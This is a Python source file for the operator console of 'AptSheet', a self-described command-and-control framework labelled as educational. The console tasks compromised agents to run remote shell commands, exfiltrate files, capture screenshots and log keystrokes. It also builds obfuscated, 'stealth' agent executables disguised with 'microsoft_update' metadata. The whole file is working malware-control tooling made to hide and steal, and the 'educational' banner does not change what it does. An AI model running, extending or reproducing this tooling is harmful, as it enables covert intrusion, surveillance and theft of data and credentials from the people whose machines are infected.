#!/usr/bin/env python3
"""
AptSheet Interactive CLI - Beautiful Metasploit-style interface
Communicates with C2 server via Unix socket (no direct API calls)
"""
import sys
import time
import socket
import json
from pathlib import Path

# Add project root to path
_project_root = str(Path(__file__).parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

# Terminal colors and emojis
class Style:
    # Colors
    RESET = '\033[0m'
    BOLD = '\033[1m'
    DIM = '\033[2m'

    # Foreground colors
    BLACK = '\033[30m'
    RED = '\033[31m'
    GREEN = '\033[32m'
    YELLOW = '\033[33m'
    BLUE = '\033[34m'
    MAGENTA = '\033[35m'
    CYAN = '\033[36m'
    WHITE = '\033[37m'

    # Bright foreground
    BRIGHT_BLACK = '\033[90m'
    BRIGHT_RED = '\033[91m'
    BRIGHT_GREEN = '\033[92m'
    BRIGHT_YELLOW = '\033[93m'
    BRIGHT_BLUE = '\033[94m'
    BRIGHT_MAGENTA = '\033[95m'
    BRIGHT_CYAN = '\033[96m'
    BRIGHT_WHITE = '\033[97m'

    # Emojis
    ROCKET = '🚀'
    TARGET = '🎯'
    SKULL = '💀'
    FIRE = '🔥'
    SHIELD = '🛡️'
    KEY = '🔑'
    LOCK = '🔒'
    UNLOCK = '🔓'
    COMPUTER = '💻'
    SATELLITE = '🛰️'
    LIGHTNING = '⚡'
    CHECK = '✅'
    CROSS = '❌'
    WARNING = '⚠️'
    INFO = 'ℹ️'
    STAR = '⭐'
    HOURGLASS = '⏳'
    GEAR = '⚙️'
    CHART = '📊'
    FILE = '📁'
    MAGNIFY = '🔍'
    BELL = '🔔'
    HEART = '💚'
    GHOST = '👻'

    @staticmethod
    def success(text):
        return f"{Style.BRIGHT_GREEN}{text}{Style.RESET}"

    @staticmethod
    def error(text):
        return f"{Style.BRIGHT_RED}{text}{Style.RESET}"

    @staticmethod
    def warning(text):
        return f"{Style.BRIGHT_YELLOW}{text}{Style.RESET}"

    @staticmethod
    def info(text):
        return f"{Style.BRIGHT_CYAN}{text}{Style.RESET}"

    @staticmethod
    def highlight(text):
        return f"{Style.BOLD}{Style.BRIGHT_WHITE}{text}{Style.RESET}"

    @staticmethod
    def dim(text):
        return f"{Style.DIM}{text}{Style.RESET}"


class CLIClient:
    """Unix socket client for communicating with C2 server"""

    def __init__(self, socket_path="/tmp/aptsheet_cli.sock"):
        self.socket_path = socket_path

    def send_command(self, command: str, params: dict = None) -> dict:
        """Send command to C2 server and get response"""
        try:
            # Create socket
            client = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            client.settimeout(30.0)

            # Connect
            client.connect(self.socket_path)

            # Send request
            request = {
                'command': command,
                'params': params or {}
            }
            client.sendall(json.dumps(request).encode('utf-8'))

            # Receive response
            data = b""
            while True:
                chunk = client.recv(4096)
                if not chunk:
                    break
                data += chunk
                if len(chunk) < 4096:
                    break

            client.close()

            response = json.loads(data.decode('utf-8'))
            return response

        except FileNotFoundError:
            return {
                'success': False,
                'error': 'C2 server not running. Start with: ./run.sh server'
            }
        except Exception as e:
            return {
                'success': False,
                'error': str(e)
            }


class AptSheetCLI:
    """Beautiful interactive CLI"""

    def __init__(self):
        self.client = CLIClient()
        self.current_agent = None
        self.running = True
        self.prompt_base = f"{Style.BOLD}{Style.RED}apt{Style.RESET}{Style.BOLD}{Style.WHITE}sheet{Style.RESET}"

    def show_banner(self):
        """Display banner"""
        banner = f"""
{Style.RED}╔════════════════════════════════════════════════════════════════════════╗
║                                                                        ║
║     {Style.BOLD}{Style.BRIGHT_RED}▄▀█ █▀█ ▀█▀ █▀ █░█ █▀▀ █▀▀ ▀█▀{Style.RESET}{Style.RED}                                 ║
║     {Style.BOLD}{Style.BRIGHT_RED}█▀█ █▀▀ ░█░ ▄█ █▀█ ██▄ ██▄ ░█░{Style.RESET}{Style.RED}                                 ║
║                                                                        ║
║            {Style.BRIGHT_WHITE}Command & Control Framework{Style.RESET}{Style.RED}                            ║
║            {Style.DIM}Educational Security Research{Style.RESET}{Style.RED}                             ║
║                                                                        ║
╚════════════════════════════════════════════════════════════════════════╝{Style.RESET}

{Style.DIM}Type{Style.RESET} {Style.BRIGHT_CYAN}help{Style.RESET} {Style.DIM}for commands  |  Type{Style.RESET} {Style.BRIGHT_CYAN}exit{Style.RESET} {Style.DIM}to quit{Style.RESET}
"""
        print(banner)

    def get_prompt(self):
        """Get colored prompt"""
        if self.current_agent:
            hostname = self.current_agent['hostname'][:15]
            status_color = Style.BRIGHT_GREEN if self.current_agent['status'] == 'active' else Style.YELLOW
            status_emoji = Style.HEART if self.current_agent['status'] == 'active' else Style.HOURGLASS
            return f"{self.prompt_base} {Style.BRIGHT_BLUE}({status_emoji} {status_color}{hostname}{Style.RESET}{Style.BRIGHT_BLUE}){Style.RESET} {Style.RED}>{Style.RESET} "
        return f"{self.prompt_base} {Style.RED}>{Style.RESET} "

    def cmd_help(self, args=None):
        """Show help"""
        help_text = f"""
{Style.BOLD}{Style.BRIGHT_CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET}
{Style.BOLD}{Style.BRIGHT_WHITE}  AVAILABLE COMMANDS{Style.RESET}
{Style.BOLD}{Style.BRIGHT_CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET}

{Style.BOLD}{Style.YELLOW}  Navigation{Style.RESET}
    {Style.BRIGHT_CYAN}agents{Style.RESET}                {Style.DIM}List all registered agents{Style.RESET}
    {Style.BRIGHT_CYAN}use{Style.RESET} <agent_id>       {Style.DIM}Select agent for interaction{Style.RESET}
    {Style.BRIGHT_CYAN}info{Style.RESET}                 {Style.DIM}Show current agent details{Style.RESET}
    {Style.BRIGHT_CYAN}back{Style.RESET}                 {Style.DIM}Deselect current agent{Style.RESET}

{Style.BOLD}{Style.YELLOW}  Agent Commands{Style.RESET} {Style.DIM}(requires 'use <agent_id>' first){Style.RESET}
    {Style.BRIGHT_CYAN}shell{Style.RESET} <command>      {Style.DIM}Execute shell command{Style.RESET}
    {Style.BRIGHT_CYAN}download{Style.RESET} <path>      {Style.DIM}Exfiltrate file from agent{Style.RESET}
    {Style.BRIGHT_CYAN}sysinfo{Style.RESET}              {Style.DIM}Get system information{Style.RESET}
    {Style.BRIGHT_CYAN}screenshot{Style.RESET} [name]    {Style.DIM}Capture screenshot{Style.RESET}
    {Style.BRIGHT_CYAN}keylog_start{Style.RESET}         {Style.DIM}Start keylogger{Style.RESET}
    {Style.BRIGHT_CYAN}keylog_stop{Style.RESET}          {Style.DIM}Stop keylogger{Style.RESET}
    {Style.BRIGHT_CYAN}keylog_dump{Style.RESET}          {Style.DIM}Dump captured keystrokes{Style.RESET}
    {Style.BRIGHT_CYAN}ls{Style.RESET} [path]            {Style.DIM}List directory{Style.RESET}
    {Style.BRIGHT_CYAN}pwd{Style.RESET}                  {Style.DIM}Print working directory{Style.RESET}

{Style.BOLD}{Style.YELLOW}  Builder{Style.RESET}
    {Style.BRIGHT_CYAN}build{Style.RESET}                {Style.DIM}Build standalone agent executable{Style.RESET}
    {Style.BRIGHT_CYAN}build{Style.RESET} --help          {Style.DIM}Show builder options{Style.RESET}

{Style.BOLD}{Style.YELLOW}  System{Style.RESET}
    {Style.BRIGHT_CYAN}stats{Style.RESET}                {Style.DIM}Show server statistics{Style.RESET}
    {Style.BRIGHT_CYAN}clear{Style.RESET}                {Style.DIM}Clear screen{Style.RESET}
    {Style.BRIGHT_CYAN}help{Style.RESET}                 {Style.DIM}Show this help{Style.RESET}
    {Style.BRIGHT_CYAN}exit{Style.RESET} / {Style.BRIGHT_CYAN}quit{Style.RESET}          {Style.DIM}Exit CLI{Style.RESET}

{Style.BOLD}{Style.BRIGHT_CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET}
"""
        print(help_text)

    def cmd_agents(self, args=None):
        """List all agents"""
        print(f"\n{Style.SATELLITE} {Style.BOLD}Fetching agents...{Style.RESET}", end='', flush=True)
        response = self.client.send_command('list_agents')
        print(f"\r{' ' * 50}\r", end='')  # Clear loading message

        if not response.get('success'):
            print(f"{Style.CROSS} {Style.error(response.get('error', 'Unknown error'))}")
            return

        agents = response.get('agents', [])

        if not agents:
            print(f"{Style.INFO} {Style.dim('No agents registered yet')}\n")
            return

        # Header
        print(f"\n{Style.BOLD}{Style.BRIGHT_CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET}")
        print(f"{Style.BOLD}{Style.BRIGHT_WHITE}  {'ID':<10} {'HOSTNAME':<20} {'OS':<25} {'STATUS':<12} {'LAST SEEN':<15}{Style.RESET}")
        print(f"{Style.BOLD}{Style.BRIGHT_CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET}")

        for agent in agents:
            agent_id = agent['agent_id'][:8]
            hostname = agent['hostname'][:20]
            os_info = agent['os_info'][:25]
            status = agent['status']
            last_beacon = agent.get('last_beacon', 'never')[:15] if agent.get('last_beacon') else 'never'

            # Status emoji and color
            if status == 'active' or status == 'registered':
                status_display = f"{Style.HEART} {Style.BRIGHT_GREEN}{status.upper()}{Style.RESET}"
            else:
                status_display = f"{Style.HOURGLASS} {Style.YELLOW}{status.upper()}{Style.RESET}"

            # Current agent marker
            marker = f"{Style.FIRE} " if self.current_agent and self.current_agent['agent_id'] == agent['agent_id'] else "  "

            print(f"{marker}{Style.BRIGHT_WHITE}{agent_id:<10}{Style.RESET} {hostname:<20} {Style.DIM}{os_info:<25}{Style.RESET} {status_display:<24} {Style.DIM}{last_beacon}{Style.RESET}")

        print(f"{Style.BOLD}{Style.BRIGHT_CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{Style.RESET}")
        print(f"{Style.FIRE} {Style.BOLD}Total: {len(agents)} agent(s){Style.RESET}\n")

    def cmd_use(self, args):
        """Select agent"""
        if not args:
            print(f"{Style.WARNING} {Style.warning('Usage:')} use <agent_id>")
            return

        agent_id = args[0]
        response = self.client.send_command('get_agent', {'agent_id': agent_id})

        if not response.get('success'):
            print(f"{Style.CROSS} {Style.error(response.get('error', 'Agent not found'))}")
            return

        self.current_agent = response['agent']

        print(f"\n{Style.TARGET} {Style.BOLD}{Style.BRIGHT_GREEN}Agent selected!{Style.RESET}")
        print(f"{Style.BRIGHT_CYAN}{'─' * 50}{Style.RESET}")
        print(f"  {Style.COMPUTER} {Style.BOLD}ID:{Style.RESET}       {self.current_agent['agent_id'][:8]}")
        print(f"  {Style.GEAR} {Style.BOLD}Hostname:{Style.RESET} {self.current_agent['hostname']}")
        print(f"  {Style.SHIELD} {Style.BOLD}OS:{Style.RESET}       {self.current_agent['os_info']}")
        print(f"  {Style.HEART} {Style.BOLD}Status:{Style.RESET}   {Style.success(self.current_agent['status'])}")
        print(f"{Style.BRIGHT_CYAN}{'─' * 50}{Style.RESET}\n")

    def cmd_back(self, args=None):
        """Deselect agent"""
        if not self.current_agent:
            print(f"{Style.INFO} {Style.dim('No agent selected')}")
            return

        self.current_agent = None
        print(f"{Style.CHECK} Agent deselected")

    def cmd_shell(self, args):
        """Execute shell command"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected. Use')} {Style.BRIGHT_CYAN}use <agent_id>{Style.RESET} {Style.error('first')}")
            return

        if not args:
            print(f"{Style.WARNING} {Style.warning('Usage:')} shell <command>")
            return

        command = ' '.join(args)
        print(f"\n{Style.LIGHTNING} {Style.info('Tasking agent to execute:')} {Style.highlight(command)}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'shell',
            'args': command
        })

        if not response.get('success'):
            print(f"{Style.CROSS} {Style.error('Failed: ' + response.get('error', 'Unknown error'))}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_download(self, args):
        """Download file"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        if not args:
            print(f"{Style.WARNING} {Style.warning('Usage:')} download <file_path>")
            return

        file_path = args[0]
        print(f"\n{Style.FILE} {Style.info('Tasking agent to exfiltrate:')} {Style.highlight(file_path)}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'download',
            'args': file_path
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_sysinfo(self, args=None):
        """Get system info"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        print(f"\n{Style.MAGNIFY} {Style.info('Gathering system information...')}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'sysinfo',
            'args': ''
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_screenshot(self, args=None):
        """Capture screenshot"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        filename = args[0] if args else 'screenshot.png'
        print(f"\n{Style.MAGNIFY} {Style.info('Capturing screenshot:')} {Style.highlight(filename)}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'screenshot',
            'args': filename
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_keylog_start(self, args=None):
        """Start keylogger"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        print(f"\n{Style.KEY} {Style.info('Starting keylogger...')}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'keylog_start',
            'args': ''
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_keylog_stop(self, args=None):
        """Stop keylogger"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        print(f"\n{Style.WARNING} {Style.info('Stopping keylogger...')}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'keylog_stop',
            'args': ''
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_keylog_dump(self, args=None):
        """Dump captured keystrokes"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        print(f"\n{Style.FILE} {Style.info('Dumping captured keystrokes...')}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'keylog_dump',
            'args': ''
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_ls(self, args=None):
        """List directory"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        path = args[0] if args else '.'
        print(f"\n{Style.FILE} {Style.info('Listing directory:')} {Style.highlight(path)}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'ls',
            'args': path
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_pwd(self, args=None):
        """Print working directory"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        print(f"\n{Style.MAGNIFY} {Style.info('Getting current directory...')}")

        response = self.client.send_command('create_task', {
            'agent_id': self.current_agent['agent_id'],
            'command': 'pwd',
            'args': ''
        })

        if not response.get('success'):
            error_msg = response.get('error', 'Unknown error')
            print(f"{Style.CROSS} {Style.error('Failed: ' + error_msg)}")
            return

        task_id = response['task_id']
        print(f"{Style.CHECK} {Style.success('Task created:')} {task_id}")
        print(f"{Style.HOURGLASS} {Style.dim('Waiting for execution...')}")

        self._wait_for_task(task_id)

    def cmd_info(self, args=None):
        """Show current agent info"""
        if not self.current_agent:
            print(f"{Style.CROSS} {Style.error('No agent selected')}")
            return

        # Refresh agent data
        response = self.client.send_command('get_agent', {'agent_id': self.current_agent['agent_id']})
        if response.get('success'):
            self.current_agent = response['agent']

        agent = self.current_agent

        print(f"\n{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}")
        print(f"{Style.BOLD}{Style.BRIGHT_WHITE}  {Style.TARGET} AGENT DETAILS{Style.RESET}")
        print(f"{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}")
        print(f"  {Style.COMPUTER} {Style.BOLD}Agent ID:{Style.RESET}      {agent['agent_id']}")
        print(f"  {Style.SHIELD} {Style.BOLD}Hostname:{Style.RESET}      {agent['hostname']}")
        print(f"  {Style.GEAR} {Style.BOLD}OS:{Style.RESET}             {agent['os_info']}")
        print(f"  {Style.HEART} {Style.BOLD}Status:{Style.RESET}        {Style.success(agent['status']) if agent['status'] == 'active' else Style.warning(agent['status'])}")
        print(f"  {Style.CHART} {Style.BOLD}CPU:{Style.RESET}           {agent.get('cpu_percent', 0.0)}%")
        print(f"  {Style.CHART} {Style.BOLD}Memory:{Style.RESET}        {agent.get('memory_percent', 0.0)}%")
        print(f"  {Style.BELL} {Style.BOLD}Last Beacon:{Style.RESET}   {agent.get('last_beacon', 'never')}")

        # Recent tasks
        task_response = self.client.send_command('get_agent_tasks', {'agent_id': agent['agent_id']})
        if task_response.get('success'):
            tasks = task_response.get('tasks', [])[:5]
            if tasks:
                print(f"\n{Style.BOLD}  {Style.LIGHTNING} Recent Tasks:{Style.RESET}")
                for task in tasks:
                    status_icon = {
                        'pending': f'{Style.HOURGLASS}',
                        'running': f'{Style.FIRE}',
                        'completed': f'{Style.CHECK}',
                        'failed': f'{Style.CROSS}'
                    }.get(task['status'], '?')
                    print(f"    {status_icon} {Style.BRIGHT_WHITE}{task['command']}{Style.RESET} {Style.DIM}{task.get('args', '')[:30]}{Style.RESET}")

        print(f"{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}\n")

    def cmd_stats(self, args=None):
        """Show server stats"""
        response = self.client.send_command('get_stats')

        if not response.get('success'):
            print(f"{Style.CROSS} {Style.error(response.get('error'))}")
            return

        stats = response['stats']

        print(f"\n{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}")
        print(f"{Style.BOLD}{Style.BRIGHT_WHITE}  {Style.CHART} SERVER STATISTICS{Style.RESET}")
        print(f"{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}")
        print(f"  {Style.ROCKET} {Style.BOLD}Started:{Style.RESET}         {stats.get('started_at', 'N/A')[:19]}")
        print(f"  {Style.HEART} {Style.BOLD}Active Agents:{Style.RESET}   {Style.success(str(stats.get('active_agents', 0)))}")
        print(f"  {Style.GHOST} {Style.BOLD}Total Agents:{Style.RESET}    {stats.get('total_agents', 0)}")
        print(f"  {Style.LIGHTNING} {Style.BOLD}Total Tasks:{Style.RESET}     {stats.get('total_tasks', 0)}")
        print(f"  {Style.CHECK} {Style.BOLD}Completed:{Style.RESET}       {stats.get('completed_tasks', 0)}")
        print(f"  {Style.SATELLITE} {Style.BOLD}API Calls:{Style.RESET}       {stats.get('api_calls_today', 0)}")
        print(f"{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}\n")

    def _wait_for_task(self, task_id: str, timeout: int = 120):
        """Wait for task completion and display result"""
        start_time = time.time()
        poll_interval = 3

        while time.time() - start_time < timeout:
            time.sleep(poll_interval)

            response = self.client.send_command('get_task_status', {'task_id': task_id})
            if not response.get('success'):
                continue

            task = response['task']
            status = task['status']

            if status == 'completed':
                print(f"{Style.CHECK} {Style.success('Task completed!')}")
                result = task.get('result', '')
                if result and result != 'success':
                    self._display_result(result)
                return

            elif status == 'failed':
                print(f"{Style.CROSS} {Style.error('Task failed:')} {task.get('result', 'Unknown error')}")
                return

        print(f"{Style.WARNING} {Style.warning('Task timeout - check status later with')} {Style.BRIGHT_CYAN}info{Style.RESET}")

    def _display_result(self, session_id: str):
        """Display task result"""
        try:
            # Request result from CLI server (it handles reconstruction)
            response = self.client.send_command('get_task_result', {
                'agent_id': self.current_agent['agent_id'],
                'session_id': session_id
            })

            if not response.get('success'):
                error_msg = response.get('error', 'Unknown error')
                print(f"{Style.WARNING} {Style.warning('No data found:')} {error_msg}")
                return

            result_text = response['result']

            print(f"\n{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}")
            print(f"{Style.BOLD}{Style.BRIGHT_WHITE}  {Style.FILE} RESULT{Style.RESET}")
            print(f"{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}")
            print(result_text)
            print(f"{Style.BOLD}{Style.BRIGHT_CYAN}{'═' * 70}{Style.RESET}\n")

        except Exception as e:
            error_msg = str(e)
            print(f"{Style.CROSS} {Style.error('Error displaying result: ' + error_msg)}")

    def cmd_build(self, args):
        """Build a standalone agent executable"""
        import subprocess, os

        print(f"\n{Style.GEAR} {Style.BOLD}Agent Builder{Style.RESET}")
        print(f"{Style.BRIGHT_CYAN}{'─' * 60}{Style.RESET}")

        # Parse optional flags: build [--stealth] [--obfuscation N] [--name NAME]
        master_sheet = None
        name = 'agent'
        obfuscation = '2'
        stealth = False
        metadata = 'microsoft_update'

        platform = 'current'
        i = 0
        while i < len(args):
            if args[i] == '--master-sheet' and i + 1 < len(args):
                master_sheet = args[i + 1]; i += 2
            elif args[i] == '--name' and i + 1 < len(args):
                name = args[i + 1]; i += 2
            elif args[i] == '--obfuscation' and i + 1 < len(args):
                obfuscation = args[i + 1]; i += 2
            elif args[i] == '--stealth':
                stealth = True; i += 1
            elif args[i] == '--metadata' and i + 1 < len(args):
                metadata = args[i + 1]; i += 2
            elif args[i] == '--platform' and i + 1 < len(args):
                platform = args[i + 1]; i += 2
            elif args[i] in ('--windows', '-w'):
                platform = 'windows'; i += 1
            else:
                i += 1

        # Fall back to configured master sheet ID
        if not master_sheet:
            try:
                from common.config import MASTER_SHEET_ID
                master_sheet = MASTER_SHEET_ID
            except Exception:
                pass

        if not master_sheet:
            print(f"{Style.CROSS} {Style.error('--master-sheet <ID> required (or configure keys/master_config.json)')}")
            print(f"  {Style.DIM}Usage: build [--master-sheet ID] [--name NAME] [--obfuscation 1|2|3] [--stealth]{Style.RESET}")
            return

        print(f"  {Style.KEY} Master sheet: {master_sheet[:16]}...")
        print(f"  {Style.GEAR} Name: {name}")
        print(f"  {Style.COMPUTER} Platform: {platform}")
        print(f"  {Style.LOCK} Obfuscation: {obfuscation}")
        print(f"  {Style.SHIELD} Stealth: {'yes' if stealth else 'no'}")
        print(f"  {Style.COMPUTER} Metadata: {metadata}")
        print()

        # Project root is one level above server/
        project_root = str(Path(__file__).parent.parent)
        build_script = os.path.join(project_root, 'builder', 'build_cli.py')

        cmd = [
            sys.executable, build_script, 'build',
            '--master-sheet', master_sheet,
            '--name', name,
            '--obfuscation', obfuscation,
            '--metadata-template', metadata,
            '--platform', platform,
        ]
        if stealth:
            cmd.append('--stealth')

        print(f"{Style.ROCKET} {Style.info('Starting build...')}\n")

        try:
            process = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                cwd=project_root,
            )
            for line in process.stdout:
                print(f"  {line}", end='')
            process.wait()

            if process.returncode == 0:
                print(f"\n{Style.CHECK} {Style.success('Build completed successfully!')}")
                print(f"{Style.FILE} {Style.dim('Check build_output/dist/ for the executable')}")
            else:
                print(f"\n{Style.CROSS} {Style.error('Build failed (exit code ' + str(process.returncode) + ')')}")
        except Exception as e:
            print(f"{Style.CROSS} {Style.error(f'Build error: {e}')}")

    def cmd_clear(self, args=None):
        """Clear screen"""
        import os
        os.system('clear' if os.name != 'nt' else 'cls')
        self.show_banner()

    def cmd_exit(self, args=None):
        """Exit CLI"""
        print(f"\n{Style.GHOST} {Style.BRIGHT_MAGENTA}Exiting... Stay stealthy! {Style.SKULL}{Style.RESET}\n")
        self.running = False

    def run(self):
        """Main CLI loop"""
        self.cmd_clear()

        while self.running:
            try:
                user_input = input(self.get_prompt()).strip()

                if not user_input:
                    continue

                parts = user_input.split()
                command = parts[0].lower()
                args = parts[1:] if len(parts) > 1 else []

                # Dispatch
                if command in ['exit', 'quit']:
                    self.cmd_exit()
                elif command == 'help':
                    self.cmd_help()
                elif command == 'agents':
                    self.cmd_agents()
                elif command == 'use':
                    self.cmd_use(args)
                elif command == 'back':
                    self.cmd_back()
                elif command == 'info':
                    self.cmd_info()
                elif command == 'shell':
                    self.cmd_shell(args)
                elif command == 'download':
                    self.cmd_download(args)
                elif command == 'sysinfo':
                    self.cmd_sysinfo()
                elif command == 'screenshot':
                    self.cmd_screenshot(args)
                elif command == 'keylog_start':
                    self.cmd_keylog_start()
                elif command == 'keylog_stop':
                    self.cmd_keylog_stop()
                elif command == 'keylog_dump':
                    self.cmd_keylog_dump()
                elif command == 'ls':
                    self.cmd_ls(args)
                elif command == 'pwd':
                    self.cmd_pwd()
                elif command == 'stats':
                    self.cmd_stats()
                elif command == 'build':
                    self.cmd_build(args)
                elif command == 'clear':
                    self.cmd_clear()
                else:
                    print(f"{Style.CROSS} {Style.error('Unknown command:')} {command}")
                    print(f"{Style.INFO} {Style.dim('Type')} {Style.BRIGHT_CYAN}help{Style.RESET} {Style.dim('for available commands')}")

            except KeyboardInterrupt:
                print(f"\n{Style.INFO} {Style.dim('Use')} {Style.BRIGHT_CYAN}exit{Style.RESET} {Style.dim('to quit')}")
            except EOFError:
                self.cmd_exit()
            except Exception as e:
                print(f"{Style.CROSS} {Style.error(f'Error: {e}')}")


def main():
    """Entry point"""
    cli = AptSheetCLI()
    cli.run()


if __name__ == '__main__':
    main()
